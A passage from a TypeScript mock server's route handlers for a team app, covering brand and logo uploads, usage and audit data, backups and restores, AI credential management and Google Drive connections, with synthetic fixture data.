      if (this.settings.defaultLocale !== before) this.publish(LOCALE_CHANGED)
      if (this.settings.browserAllowAll !== policyBefore) this.publish(BROWSER_POLICY_CHANGED)
      if (this.settings.teamChat !== chatBefore) this.publish(TEAM_CHAT_CHANGED)
      // like the server: the team turning it off turns everyone's off, and they hear it
      if (webBefore && !this.webTeam()) {
        const had = [...this.webAccess]
        this.webAccess.clear()
        if (had.length) this.publish(WEB_ACCESS_CHANGED)
      }
      return { ...this.settings, speechProvider: this.speechNow() }
    },
    // ---- the brand kit, like server/src/admin/brand.ts and routes/brand.ts (prefill, stale version, logo) ----
    adminBrand: () => this.brandAdmin(),
    putAdminBrand: (c) => {
      const { version, ...input } = c.body as BrandKitFields & { version: number }
      if (input.logo === 'upload' && !this.brandLogo && !this.brandPending) throw new Fail('validation', 400, BRAND_TEXT.noUpload.ko, { 'body.logo': 'no_upload' }, { reason: 'no_upload' })
      if ((this.brandKit?.version ?? 0) !== version) fail('conflict', 409, BRAND_TEXT.stale.ko, undefined, { reason: 'stale' })
      this.brandKit = { ...input, version: version + 1, updatedAt: now() }
      // only a save makes an upload the logo; a kit without "upload" drops it
      if (input.logo === 'upload') { if (this.brandPending) this.brandLogo = this.brandPending } else this.brandLogo = null
      this.brandPending = null
      return this.brandAdmin()
    },
    putAdminBrandLogo: async (c) => {
      const bytes = new Uint8Array(await c.req.arrayBuffer())
      const r = bytes.byteLength > TEAM_ICON_MAX_BYTES ? ({ ok: false, problem: 'too_big' } as const) : checkTeamIcon(bytes, c.query.type!)
      if (!r.ok) {
        if (r.problem === 'too_big') fail('payload_too_large', 413, TEAM_ICON_TEXT.too_big.ko)
        throw new Fail('validation', 400, TEAM_ICON_TEXT[r.problem].ko, { body: r.problem }, { reason: r.problem })
      }
      this.brandPending = { bytes, type: r.type, width: r.width, height: r.height, version: sha256Hex(bytes).slice(0, 16) }
      return { version: this.brandPending.version, width: r.width, height: r.height, size: bytes.byteLength }
    },
    deleteAdminBrandLogo: () => { this.brandPending = null; return undefined },
    brand: () => { const { kit, saved, tokens } = this.brandAdmin(); return { kit, saved, tokens } },
    // ---- a project's own brand kit, like server/src/routes/project-brand.ts ----
    getProjectBrand: (c) => this.projectBrandOf(c.params.id!, c.user),
    putProjectBrand: (c) => {
      const id = c.params.id!
      const cur = this.projectBrandOf(id, c.user)
      if (!cur.canEdit) fail('forbidden', 403, undefined, undefined, { reason: 'project_brand_read_only' })
      const body = c.body as (BrandKitFields & { own: true; version: number }) | { own: false; version: number }
      const had = this.projectBrands.get(id)
      if ((had?.version ?? 0) !== body.version) fail('conflict', 409, BRAND_TEXT.stale.ko, undefined, { reason: 'stale' })
      const logos = this.projectBrandLogos.get(id) ?? { live: null, pending: null }
      if (!body.own) { this.projectBrands.delete(id); this.projectBrandLogos.delete(id); return this.projectBrandOf(id, c.user) }
      const { own: _o, version, ...input } = body
      if (input.logo === 'upload' && !logos.live && !logos.pending) throw new Fail('validation', 400, BRAND_TEXT.noUpload.ko, { 'body.logo': 'no_upload' }, { reason: 'no_upload' })
      this.projectBrands.set(id, { ...input, version: version + 1, updatedAt: now() })
      this.projectBrandLogos.set(id, input.logo === 'upload' ? { live: logos.pending ?? logos.live, pending: null } : { live: null, pending: null })
      return this.projectBrandOf(id, c.user)
    },
    putProjectBrandLogo: async (c) => {
      const id = c.params.id!
      if (!this.projectBrandOf(id, c.user).canEdit) fail('forbidden', 403)
      const bytes = new Uint8Array(await c.req.arrayBuffer())
      const r = bytes.byteLength > TEAM_ICON_MAX_BYTES ? ({ ok: false, problem: 'too_big' } as const) : checkTeamIcon(bytes, c.query.type!)
      if (!r.ok) {
        if (r.problem === 'too_big') fail('payload_too_large', 413, TEAM_ICON_TEXT.too_big.ko)
        throw new Fail('validation', 400, TEAM_ICON_TEXT[r.problem].ko, { body: r.problem }, { reason: r.problem })
      }
      const pending = { bytes, type: r.type, width: r.width, height: r.height, version: sha256Hex(bytes).slice(0, 16) }
      this.projectBrandLogos.set(id, { live: this.projectBrandLogos.get(id)?.live ?? null, pending })
      return { version: pending.version, width: r.width, height: r.height, size: bytes.byteLength }
    },
    deleteProjectBrandLogo: (c) => {
      const id = c.params.id!
      if (!this.projectBrandOf(id, c.user).canEdit) fail('forbidden', 403)
      const l = this.projectBrandLogos.get(id)
      if (l) l.pending = null
      return undefined
    },
    getProjectBrandLogo: (c) => {
      const id = c.params.id!
      const cur = this.projectBrandOf(id, c.user)
      const src = c.query.source ?? (cur.own ? cur.kit.logo : null)
      if (src === 'pending' && !cur.canEdit) fail('forbidden', 403)
      const l = this.projectBrandLogos.get(id)
      const logo = src === 'team-icon' ? this.teamIcon : src === 'upload' ? l?.live ?? null : src === 'pending' ? l?.pending ?? null : null
      if (!logo) return fail('not_found', 404)
      return new Response(logo.bytes as unknown as BodyInit, { headers: { 'content-type': logo.type, 'cache-control': 'private, no-cache', 'x-content-type-options': 'nosniff', 'content-security-policy': "default-src 'none'; sandbox" } })
    },
    brandLogo: (c) => {
      const site = c.req.headers.get('sec-fetch-site')
      if (site !== null && site !== 'same-origin') fail('forbidden', 403, undefined, undefined, { reason: 'cross_site' })
      if (c.query.source && c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403, undefined, undefined, { reason: 'source' })
      const source = c.query.source ?? this.brandFields().logo
      const logo = source === 'team-icon' ? this.teamIcon : source === 'upload' ? this.brandLogo : source === 'pending' ? this.brandPending : null
      if (!logo) return fail('not_found', 404)
      return new Response(logo.bytes as unknown as BodyInit, { headers: { 'content-type': logo.type, 'cache-control': 'private, no-cache', 'x-content-type-options': 'nosniff', 'content-security-policy': "default-src 'none'; sandbox" } })
    },
    // like server/src/admin/team-icon.ts: the same checks (shared/src/team-icon.ts) and words
    putTeamIcon: async (c) => {
      const bytes = new Uint8Array(await c.req.arrayBuffer())
      const r = bytes.byteLength > TEAM_ICON_MAX_BYTES ? ({ ok: false, problem: 'too_big' } as const) : checkTeamIcon(bytes, c.query.type)
      if (!r.ok) {
        const message = TEAM_ICON_TEXT[r.problem].ko
        if (r.problem === 'too_big') fail('payload_too_large', 413, message)
        throw new Fail('validation', 400, message, { body: r.problem }, { reason: r.problem })
      }
      this.teamIcon = { bytes, type: r.type, width: r.width, height: r.height, version: sha256Hex(bytes).slice(0, 16) }
      this.publish(TEAM_ICON_CHANGED)
      return { version: this.teamIcon.version, type: r.type, width: r.width, height: r.height, size: bytes.byteLength }
    },
    deleteTeamIcon: (c) => {
      // with a version (the undo of a logo from the website): never a newer one
      const version = (c.query as { version?: string }).version
      if (version && this.teamIcon && this.teamIcon.version !== version) fail('conflict', 409, undefined, undefined, { reason: 'stale' })
      if (this.teamIcon) this.publish(TEAM_ICON_CHANGED)
      this.teamIcon = null
      return undefined
    },
    // like server/src/admin/team-icon-site.ts: the saved profile's website, the staged test icon or "not found"
    teamIconFromSite: () => {
      if (!this.companyProfile?.website?.trim()) fail('conflict', 409, SITE_ICON_TEXT.noWebsite.ko, undefined, { reason: 'no_website' })
      if (this.siteRun.status === 'running') fail('busy', 409, SITE_ICON_TEXT.busy.ko, undefined, { reason: 'busy' })
      if (this.siteIconAiMs !== null) { this.siteIconAiLater(this.siteIcon, false); return { pending: true as const } }
      const r = this.siteIcon ? checkTeamIcon(this.siteIcon, 'image/png') : null
      if (!this.siteIcon || !r?.ok) return fail('not_found', 404, SITE_ICON_TEXT.notFound.ko, undefined, { reason: 'not_found' })
      this.teamIcon = { bytes: this.siteIcon, type: r.type, width: r.width, height: r.height, version: sha256Hex(this.siteIcon).slice(0, 16) }
      this.publish(TEAM_ICON_CHANGED)
      return { version: this.teamIcon.version, type: r.type, width: r.width, height: r.height, size: this.siteIcon.byteLength }
    },
    teamIconSiteRun: () => this.siteRun,
    // like server/src/admin/budgets.ts usage: made-up rows per Group by; with series=1 the same rows spread over the
    // last three days of the range (tokens per day by key, adding up to the rows), with facets=1 the filter choices.
    // A person filter (user=bob) keeps only that person's row and totals.
    usage: (c) => {
      const rows = c.query.groupBy === 'skill'
        ? [{ key: 'skills/report.md', label: '주간 보고서', turns: 12, inputTokens: 12000, outputTokens: 3400, costUsd: 0.42 }]
        : c.query.groupBy === 'model'
          ? [{ key: 'model-test', label: 'model-test', turns: 15, inputTokens: 14000, outputTokens: 4100, costUsd: 0.47 }]
          : [{ key: 'olga', label: 'Olga', turns: 12, inputTokens: 12000, outputTokens: 3400, costUsd: 0.42 }, { key: 'bob', label: 'Bob', turns: 3, inputTokens: 2000, outputTokens: 700, costUsd: 0.05 }]
      const only = c.query.user && c.query.groupBy === 'user' ? rows.filter((r) => r.key === c.query.user) : rows
      const totals = c.query.user === 'bob' ? { turns: 3, inputTokens: 2000, outputTokens: 700, costUsd: 0.05 } : { turns: 15, inputTokens: 14000, outputTokens: 4100, costUsd: 0.47 }
      const to = new Date(c.query.to ?? now())
      const day = (back: number) => new Date(to.getTime() - (back + 1) * 86_400_000 + 3600_000).toISOString().slice(0, 10)
      const split = [0.5, 0.3, 0.2]
      const series = c.query.series ? only.flatMap((r) => split.map((f, i) => ({ day: day(i), key: c.query.groupBy === 'day' ? 'all' : r.key, turns: Math.round(r.turns * f), inputTokens: Math.round(r.inputTokens * f), outputTokens: Math.round(r.outputTokens * f) }))) : undefined
      const facets = c.query.facets ? {
        users: [{ key: 'bob', label: 'Bob' }, { key: 'olga', label: 'Olga' }],
        engines: [{ key: 'claude-code', label: 'claude-code' }, { key: 'codex', label: 'codex' }],
        models: [{ key: '', label: '(default)' }, { key: 'model-test', label: 'model-test' }],
        credentials: [],
        groups: this.groups.map((g) => ({ key: g.id, label: g.name })),
      } : undefined
      return { from: c.query.from ?? now(), to: c.query.to ?? now(), rows: only, totals, ...(series ? { series } : {}), ...(facets ? { facets } : {}) }
    },
    // like server/src/admin/audit.ts listAudit: newest first, filtered by kind, person, path (file events only) and
    // [from, to); paged by an index cursor. Made-up rows: today's invite first, repeats, a refused AI tool call, a team
    // skill change yesterday, and a sign-in every day before that (enough to scroll and to need "Load more").
    audit: (c) => {
      const f = c.query
      const rows = auditRows().filter((e) => (!f.source || e.source === f.source) && (!f.actor || e.actor?.id === f.actor)
        && (f.path === undefined || (e.source === 'file' && (e.target === f.path || (e.target ?? '').startsWith(f.path + '/'))))
        && (!f.from || e.at >= new Date(f.from).toISOString()) && (!f.to || e.at < new Date(f.to).toISOString()))
      const start = f.cursor ? Number(f.cursor) : 0
      const limit = Number(f.limit ?? 50)
      const items = rows.slice(start, start + limit)
      return { items, nextCursor: start + limit < rows.length ? String(start + limit) : null }
    },
    diagnostics: () => ({ version: this.serverVersion, host: { os: 'darwin', arch: 'arm64', hostname: 'mac-mini' }, disk: { teamFolderFreeBytes: 500e9, dataFreeBytes: 500e9 }, queue: { running: 0, queued: 0, concurrency: 2 }, checks: [{ id: 'relay', group: 'relay', label: 'Relay connection', status: 'warn', detail: 'Relay not configured (dev)' }, { id: 'disk', group: 'disk', label: 'Disk space', status: 'ok', detail: null }], generatedAt: now() }),
    updateStatus: () => ({ current: this.serverVersion, channel: 'stable', available: null, lastCheckedAt: now(), previous: null, managed: this.cloud }),
    // like server/src/system/restart.ts: the whole app (a supervisor), no AI-only (a dev launcher), nothing waits
    restartStatus: (c) => ({ options: { server: true, ai: false }, now: c.user.role === 'owner', running: 0, waiting: null, last: null, failed: null, blocked: null, watchdogGaveUp: null }),
    // like server/src/system/after-update.ts: the HWP plugin to-do while the plugin is not on and not dismissed
    afterUpdateActions: () => ({
      items: this.afterDismissed.includes('hwp-plugin') || this.plugins.installed.some((p) => p.id === 'app.trina.hwp-preview' && p.enabled) ? [] : [{ id: 'hwp-plugin', since: '0.4.0-beta.2', to: '/admin/plugins?focus=app.trina.hwp-preview' }],
    }),
    dismissAfterUpdate: (c) => { if (c.params.id !== 'hwp-plugin') fail('not_found', 404); if (!this.afterDismissed.includes(c.params.id)) this.afterDismissed.push(c.params.id); return undefined },
    // like server/src/system/storage.ts: a 50 GB disk, 41 GB used (over 80%); the plan on Team AX Cloud
    storage: () => ({
      totalBytes: 50 * 1024 ** 3, usedBytes: 41 * 1024 ** 3, freeBytes: 9 * 1024 ** 3, percent: 82, level: 'warn', reserveBytes: 1024 ** 3, writesRefused: false, graceEndsAt: null,
      breakdown: { kept: 1.2 * 1024 ** 3, rooms: 6.4 * 1024 ** 3, team: 23.6 * 1024 ** 3, history: 4 * 1024 ** 3, trash: 3 * 1024 ** 3, backups: 2 * 1024 ** 3, models: 0.5 * 1024 ** 3, data: 0.3 * 1024 ** 3, app: 0.2 * 1024 ** 3, other: 1024 ** 3 },
      measuredAt: now(), planDiskGiB: this.cloud ? 50 : null, cleanupAskedAt: this.cleanupAskedAt,
    }),
    // like server/src/system/storage-cleanup.ts: once a day, the answer only the time
    askStorageCleanup: () => ({ askedAt: (this.cleanupAskedAt ??= now()) }),
    // like server/src/system/managed.ts: the plan card and the operator's notices on Team AX Cloud (none self-hosted)
    plan: (c) => ({
      plan: this.cloud ? {
        id: 'team', name: ({ ko: '팀', en: 'Team', id: 'Tim', ja: 'チーム', es: 'Equipo', zh: '团队' } as Record<string, string>)[c.user.locale ?? 'ko'] ?? 'Team', maxConcurrency: 3, concurrency: Math.min(3, this.settings.concurrency),
        maxActiveMembers: 12, activeMembers: this.users.filter((u) => u.status === 'active').length, diskGiB: 50, memoryMiB: 4096, cpuCores: 3,
        localBackupRetentionDays: 3, links: { account: 'https://app.teamax.example/billing', status: 'https://status.teamax.example', support: 'support@teamax.example' },
        updatedAt: now(),
      } : null,
    }),
    managedNotices: (c) => ({
      items: !this.cloud ? [] : [
        ...(c.user.role === 'owner' ? [{ id: 'grant-1', level: 'critical' as const, text: '지원팀이 11월 6일 18시까지 진단 접근 권한을 가지고 있어요', link: null, until: null, dismissible: false }] : []),
        { id: 'maint-1', level: 'info' as const, text: '오늘 밤 2시에 점검이 있어요', link: 'https://status.teamax.example', until: null, dismissible: true },
      ],
    }),
    // retentionDays as the real server answers it: the hosted plan's 3 (POST /__test/cloud), else 14
    listBackups: () => ({ items: [{ id: 'b1', kind: 'daily', createdAt: now(), size: 123456, scope: 'full' }], lastRestore: this.lastRestore, retentionDays: this.cloud ? 3 : 14 }),
    startBackup: (c) => {
      const id = uuidv7()
      const job: Job = { id, kind: 'backup', status: 'running', progress: 0, message: 'Backing up', result: null, error: null, createdAt: now(), finishedAt: null }
      this.jobs.set(id, job)
      setTimeout(() => this.publish({ type: 'job.progress', data: { jobId: id, kind: 'backup', progress: 0.5, message: 'Copying database' } }), 50)
      setTimeout(() => {
        Object.assign(job, { status: 'done', progress: 1, result: { backupId: 'b2', size: 999, createdAt: now() }, finishedAt: now() })
        this.publish({ type: 'job.done', data: { job } })
      }, 200)
      void c
      return { status: 202, body: { jobId: id } }
    },
    // the export (server/src/system/export.ts): a job that ends with where the archive was written (the owner's folder)
    startExport: (c) => {
      const id = uuidv7()
      const job: Job = { id, kind: 'export', status: 'running', progress: 0, message: 'Exporting', result: null, error: null, createdAt: now(), finishedAt: null }
      this.jobs.set(id, job)
      const path = `users/${c.user.id}/exports/mycel-export-20261113-0900.tar.zst${c.body.password ? '.age' : ''}`
      setTimeout(() => {
        Object.assign(job, { status: 'done', progress: 1, result: { path, size: 4096 }, finishedAt: now() })
        this.publish({ type: 'job.done', data: { job } })
      }, 200)
      return { status: 202, body: { jobId: id } }
    },
    // the restore: owner-reauth like the server (a wrong password is 403 with fields['body.password']); the job only
    // stages it (the server applies it at its next start)
    startRestore: (c) => {
      if (c.body.password !== this.passwords.get(c.user.username)) fail('forbidden', 403, '비밀번호가 맞지 않아요. 다시 입력해 주세요.', { 'body.password': 'wrong password' })
      const id = uuidv7()
      const job: Job = { id, kind: 'restore', status: 'running', progress: 0, message: 'Checking the backup', result: null, error: null, createdAt: now(), finishedAt: null }
      this.jobs.set(id, job)
      setTimeout(() => {
        Object.assign(job, { status: 'done', progress: 1, result: { backupId: c.body.backupId, restoredAt: now(), lostSince: now() }, finishedAt: now() })
        this.publish({ type: 'job.done', data: { job } })
      }, 200)
      return { status: 202, body: { jobId: id } }
    },
    connection: () => this.connection,
    updateConnection: (c) => {
      if (c.body.password !== OWNER_PASSWORD) fail('forbidden', 403)
      if (!(this.connection.availableModes ?? []).includes(c.body.mode)) fail('conflict', 409, 'This connection mode is not available in this version yet.')
      if (c.body.mode !== 'direct-only' && !(c.body.teamName ?? this.connection.teamName)) fail('validation', 400)
      const was = this.connection
      this.connection = { ...was, mode: c.body.mode, teamName: c.body.teamName ?? was.teamName, state: c.body.mode === 'direct-only' ? 'disabled' : 'connecting', detail: 'Applies after the server restarts.' }
      // like the real server: the answer still has the old address; the new one is registered at the restart, so later reads have it
      if (c.body.mode === 'self-relay' && c.body.relayUrl) this.connection.address = `https://${this.connection.teamName}.${new URL(c.body.relayUrl).hostname.split('.').slice(1).join('.')}`
      else if (was.address && this.connection.teamName !== was.teamName) this.connection.address = was.address.replace(`//${was.teamName}.`, `//${this.connection.teamName}.`)
      return { ...this.connection, address: was.address }
    },
    // like a server outside office mode (no automatic office updates)
    officeUpdateStatus: () => null,
    officeUpdateAction: () => fail('conflict', 409, '사무실 모드가 아니라 자동 업데이트가 없어요.'),
    // like server/src/office/claude-mcp-notice.ts outside office mode: no Claude Code connections were removed, so no notice
    officeClaudeMcpNotice: () => null,
    // ---------------- AI connections (like server/src/routes/credentials.ts) ----------------
    listCredentials: () => ({ items: this.credentials.map((c) => this.credentialView(c)), memberOwn: this.credMemberOwn, sharedSubscriptions: this.credSharedSubscriptions, allowedKinds: ['anthropic-oauth', 'anthropic-api-key', 'chatgpt', 'openai-api-key'], pricesAsOf: '2026-10-22', ...(this.hostSignIn ? { guestAiUnavailable: 'host_sign_in' as const } : {}) }),
    sealingKey: () => this.sealer.publicKey(),
    createCredential: async (c) => {
      return { status: 201, body: await this.addCredential(c.user, c.body, false) }
    },
    createMyCredential: async (c) => {
      if (!this.personalAllowed(c.user.id)) fail('forbidden', 403)
      return { status: 201, body: await this.addCredential(c.user, c.body, true) }
    },
    updateCredential: (c) => {
      const x = this.credentials.find((y) => y.id === c.params.id) ?? fail('not_found', 404)
      if (c.body.label !== undefined) x.label = c.body.label
      if (c.body.priority !== undefined) x.priority = c.body.priority
      if (c.body.disabled !== undefined) { x.disabled = c.body.disabled; x.state = x.disabled ? 'disabled' : 'ok' }
      if (c.body.assignments) x.assignments = c.body.assignments.map((a: { subjectType: 'group' | 'user'; subjectId: string }) => ({ ...a, name: a.subjectType === 'group' ? this.groups.find((g) => g.id === a.subjectId)?.name ?? a.subjectId : this.users.find((u) => u.id === a.subjectId)?.name ?? a.subjectId }))
      if (c.body.spendLimit) x.spendLimit = c.body.spendLimit
      this.credentials.sort((a, b) => a.priority - b.priority)
      return x
    },
    replaceCredentialSecret: async (c) => {
      const x = this.credentials.find((y) => y.id === c.params.id) ?? fail('not_found', 404)
      await this.sealer.unseal(c.body.sealed, 'credential.replace').catch(() => fail('validation', 400))
      x.state = 'ok'; x.detail = null
      return x
    },
    deleteCredential: (c) => {
      if (!this.credentials.some((x) => x.id === c.params.id)) fail('not_found', 404)
      this.credentials = this.credentials.filter((x) => x.id !== c.params.id)
      return undefined
    },
    deleteMyCredential: (c) => {
      const x = this.credentials.find((y) => y.id === c.params.id && y.owner?.id === c.user.id) ?? fail('not_found', 404)
      this.credentials = this.credentials.filter((y) => y.id !== x.id)
      return undefined
    },
    checkCredential: (c) => {
      const x = this.credentials.find((y) => y.id === c.params.id) ?? fail('not_found', 404)
      if (x.state === 'unverified') { x.state = 'ok'; x.detail = null; x.checkedAt = now() }
      return x
    },
    updateCredentialSettings: (c) => {
      if (c.body.sharedSubscriptions === true && !this.credSharedSubscriptions && c.body.acknowledgedSharedSubscriptionRisk !== true) fail('validation', 400)
      if (c.body.memberOwn !== undefined) this.credMemberOwn = c.body.memberOwn
      if (c.body.sharedSubscriptions !== undefined) this.credSharedSubscriptions = c.body.sharedSubscriptions
      return { memberOwn: this.credMemberOwn, sharedSubscriptions: this.credSharedSubscriptions }
    },
    myCredentials: (c) => ({ allowed: this.personalAllowed(c.user.id), allowedKinds: ['anthropic-oauth', 'anthropic-api-key', 'chatgpt', 'openai-api-key'], items: this.credentials.filter((x) => x.owner?.id === c.user.id) }),
    startCredentialLogin: (c) => {
      if (!this.credSharedSubscriptions) fail('forbidden', 403)
      return { status: 202, body: this.startLogin(c.user, c.body.label, false, c.body.reconnectId, c.body.kind) }
    },
    startMyCredentialLogin: (c) => {
      if (!this.personalAllowed(c.user.id)) fail('forbidden', 403)
      return { status: 202, body: this.startLogin(c.user, c.body.label, true, c.body.reconnectId, c.body.kind) }
    },
    submitCredentialLoginCode: (c) => this.loginCode(c.params.id, c.user, c.body.sealed),
    submitMyCredentialLoginCode: (c) => this.loginCode(c.params.id, c.user, c.body.sealed),
    getCredentialLogin: (c) => this.loginOf(c.params.id, c.user),
    getMyCredentialLogin: (c) => this.loginOf(c.params.id, c.user),
    // like the server (credentials/login.ts slot): taken or not, and until when at the latest; never whose
    myCredentialLoginSlot: () => {
      const running = [...this.credLogins.values()].find((x) => x.state === 'starting' || x.state === 'code' || x.state === 'checking')
      return running ? { busy: true, expiresAt: running.expiresAt } : { busy: false }
    },
    cancelCredentialLogin: (c) => { this.cancelLogin(c.params.id, c.user, true); return undefined },
    cancelMyCredentialLogin: (c) => { this.cancelLogin(c.params.id, c.user); return undefined },

    // Google Drive (server/src/routes/drive.ts): this test server has no Google client, like a server not set up for it.
    // e2e tests that need the other states answer these addresses themselves (test/e2e/drive.spec.ts).
    myDriveConnection: (c) => (this.driveClient === 'none'
      ? { configured: false, status: 'disabled', account: null, scopes: [], expiresAt: null, personalAllowed: this.driveMembers, teamShares: [] }
      : { configured: true, status: 'disconnected', account: null, scopes: [], expiresAt: null, personalAllowed: this.driveMembers, hostedApp: this.googleOwn.hosted && !this.googleOwn.active,
          teamShares: this.driveShares.filter((x) => x.status === 'connected' && this.driveShareCovers(x, c.user)).map((x) => ({ id: x.id, name: x.name, folders: x.folders, wholeDrive: x.wholeDrive })) }),
    authorizeDrive: () => {
      return { flowId: 'personal-flow', authorizationUrl: 'https://accounts.google.com/o/oauth2/v2/auth?state=synthetic', expiresAt: new Date(Date.now() + 600_000).toISOString() }
    },
    // the share sign-in (mock Google): pending once, then the synthetic account is back
    driveFlow: (c) => {
      const f = this.driveShareFlow
      if (!f || f.id !== c.params.id) fail('not_found', 404, 'drive_not_found')
      return { flowId: f!.id, state: f!.polls++ < 1 ? 'pending' : 'ready', account: { name: 'Admin Fixture', email: 'drive-admin@example.test' }, expiresAt: new Date(Date.now() + 600_000).toISOString(), reason: null }
    },
    cancelDriveFlow: () => { this.driveShareFlow = null; return undefined },
    // the old members' switch: changes nothing (docs/DECISIONS.md "No members' switch for connectors")
    setDriveMembers: () => this.driveAdminStatus(),
    listDriveShares: () => ({ items: this.driveShares.map((x) => ({ ...x, usedBy: this.driveShareUsers(x) })) }),
    authorizeDriveShare: (c) => {
      this.driveShareFlow = { id: 'share-flow-' + uuidv7(), shareId: c.body.shareId ?? null, polls: 0 }
      return { flowId: this.driveShareFlow.id, authorizationUrl: 'https://accounts.google.com/o/oauth2/v2/auth?state=synthetic-share', expiresAt: new Date(Date.now() + 600_000).toISOString() }
    },
    completeDriveShareFlow: (c) => {
      const f = this.driveShareFlow
      if (!f || f.id !== c.params.id) fail('not_found', 404, 'drive_not_found')
      this.driveShareFlow = null
      const at = now(), me = { id: c.user.id, name: c.user.name }
      if (f!.shareId) {
        const x = this.driveShares.find((y) => y.id === f!.shareId)
        if (!x) fail('not_found', 404, 'drive_not_found')
        Object.assign(x!, { status: 'connected', reason: null, owner: me, updatedAt: at })
        return { ...x!, usedBy: this.driveShareUsers(x!) }
      }
      const name = (c.body.name ?? '').trim() || 'Company Drive'
      if (this.driveShares.some((y) => y.name.toLowerCase() === name.toLowerCase())) fail('conflict', 409, 'drive_name_taken')
      const x: MockDriveShare = { id: uuidv7(), name, account: { name: 'Admin Fixture', email: 'drive-admin@example.test' }, owner: me, folders: [], wholeDrive: false,
        access: { everyone: false, groups: [], users: [] }, status: 'connected', reason: null, usedBy: 0, createdAt: at, updatedAt: at }
      this.driveShares.push(x)
      return x
    },
    driveShareFolders: (c) => {
      const q = (c.query.q ?? '').trim().toLowerCase()
      const all = q ? [...this.driveTopFolders(), ...DRIVE_SUBFOLDERS] : this.driveTopFolders()
      return { items: all.filter((f) => !q || f.name.toLowerCase().includes(q)) }
    },
    updateDriveShare: (c) => {
      const x = this.driveShares.find((y) => y.id === c.params.id)
      if (!x) fail('not_found', 404, 'drive_not_found')
      const b = c.body
      if (b.name !== undefined && this.driveShares.some((y) => y.id !== x!.id && y.name.toLowerCase() === b.name!.trim().toLowerCase())) fail('conflict', 409, 'drive_name_taken')
      const known = [...this.driveTopFolders(), ...DRIVE_SUBFOLDERS]
      if (b.folders && b.folders.some((id: string) => !known.some((f) => f.id === id))) fail('bad_request', 400, 'drive_folder_invalid')
      if (b.name !== undefined) x!.name = b.name.trim()
      if (b.wholeDrive !== undefined) x!.wholeDrive = b.wholeDrive
      if (b.folders) x!.folders = x!.wholeDrive ? [] : b.folders.map((id: string) => known.find((f) => f.id === id)!)
      if (b.access) x!.access = b.access
      x!.updatedAt = now()
      return { ...x!, usedBy: this.driveShareUsers(x!) }
    },
    stopDriveShare: (c) => {
      if (!this.driveShares.some((y) => y.id === c.params.id)) fail('not_found', 404, 'drive_not_found')
      this.driveShares = this.driveShares.filter((y) => y.id !== c.params.id)
      return { stopped: true, revocation: 'revoked' }
    },
    // Admin › App connectors (integrations/google-drive/admin-setup.ts): this test server has a public address, so an
    // admin can set Google up; a file must list the redirect URI, like the real server checks.
    driveAdminStatus: () => this.driveAdminStatus(),
    setDriveClient: (c) => {
      const redirect = this.driveAdminStatus().redirectUri!
      if (c.body.file !== undefined) {
        let j: { web?: { redirect_uris?: unknown } } | null = null
        try { j = JSON.parse(c.body.file) } catch { fail('bad_request', 400, 'drive_client_invalid') }
        if (!j?.web) fail('bad_request', 400, 'drive_client_invalid')
        if (!Array.isArray(j!.web!.redirect_uris) || !j!.web!.redirect_uris.includes(redirect)) fail('bad_request', 400, 'drive_client_redirect')
      }
      this.driveClient = 'app'
      this.settleServiceRequests()
      return this.driveAdminStatus()
    },

    // the company's own Google app for all five (server/src/integrations/google-drive/own-app.ts): only where the
    // hosting service is the Google sign-in; a file must list both return addresses, like the real server checks
    googleOwnApp: () => this.googleOwnStatus(),
    setGoogleOwnApp: (c) => {
      const st = this.googleOwnStatus()
      if (st.blocked || !st.returnAddresses) fail('conflict', 409, 'google_own_app_not_service', undefined, { reason: st.blocked ?? 'public_host' })
      const own = (reason: string) => fail('bad_request', 400, `google_own_app_${reason}`, undefined, { reason })
      if (c.body.file !== undefined) {
        let j: { web?: { redirect_uris?: unknown; client_id?: unknown; client_secret?: unknown } } | null = null
        try { j = JSON.parse(c.body.file) } catch { own('client_invalid') }
        if (!j?.web || typeof j.web.client_id !== 'string' || typeof j.web.client_secret !== 'string') own('client_invalid')
        const uris = Array.isArray(j!.web!.redirect_uris) ? j!.web!.redirect_uris : []
        if (!uris.includes(st.returnAddresses!.drive)) own('client_redirect_drive')
        if (!uris.includes(st.returnAddresses!.apps)) own('client_redirect_apps')
      } else if (!/\.apps\.googleusercontent\.com$/.test(c.body.clientId ?? '')) own('client_invalid')
      // the real server asks Google first: a client ID it does not know (here: one starting "unknown-") is refused
      const id = c.body.file !== undefined ? (JSON.parse(c.body.file) as { web: { client_id: string } }).web.client_id : c.body.clientId ?? ''
      if (id.startsWith('unknown-')) own('client_unknown')
      this.googleOwn = { ...this.googleOwn, active: true, stale: false, by: { id: c.user.id, name: c.user.name }, at: now() }
      this.googleApps.ownApp = true
      this.googleSignInsEnded()
      return this.googleOwnStatus()
    },
    removeGoogleOwnApp: () => {
      if (this.googleOwn.active) {
        this.googleOwn = { ...this.googleOwn, active: false, stale: false, by: null, at: null }
        this.googleApps.ownApp = false
        this.googleSignInsEnded()
      }
      return this.googleOwnStatus()
    },

    // Gmail, Google Calendar, Google Docs, Google Sheets (shared/src/api/google-apps.ts; test/mock/googleApps.ts)
    myGoogleApps: (c) => this.googleApps.list(c.user.id),
    authorizeGoogleApp: (c) => {
      const app = this.googleApps.app(c.params.app) ? c.params.app as GoogleAppId : fail('not_found', 404)
      return this.googleApps.authorize(app, c.user.id, { name: c.user.name, email: `${c.user.username}@example.test` }) ?? fail('forbidden', 403, 'google_app_unavailable')
    },
    googleAppFlow: (c) => this.googleApps.poll(c.params.app as GoogleAppId, c.params.id!, c.user.id) ?? fail('not_found', 404, 'google_app_flow_not_found'),
    completeGoogleAppFlow: (c) => this.googleApps.complete(c.params.app as GoogleAppId, c.params.id!, c.user.id) ?? fail('not_found', 404, 'google_app_flow_not_found'),
    cancelGoogleAppFlow: (c) => { this.googleApps.cancel(c.params.id!); return undefined },
    updateGoogleApp: (c) => {
      const a = this.googleApps.app(c.params.app)
      const conn = a?.conns.get(c.user.id) ?? fail('not_found', 404, 'google_app_not_connected')
      conn.writePolicy = c.body.writePolicy
      return this.googleApps.view(c.params.app as GoogleAppId, c.user.id)
    },
    disconnectGoogleApp: (c) => (this.googleApps.app(c.params.app) ? this.googleApps.disconnect(c.params.app as GoogleAppId, c.user.id) : fail('not_found', 404)),
    googleAppsAdminStatus: () => ({ apps: GOOGLE_APP_LIST.map((id) => this.googleApps.adminStatus(id, this.driveClient !== 'none')) }),
    setGoogleAppClient: (c) => {
      const app = this.googleApps.app(c.params.app) ?? fail('not_found', 404)
      if (app.blocked) fail('forbidden', 403, 'google_app_blocked')
      if (c.body.sameAsDrive) {
        if (this.driveClient === 'none') fail('bad_request', 400, 'google_app_no_drive_app')
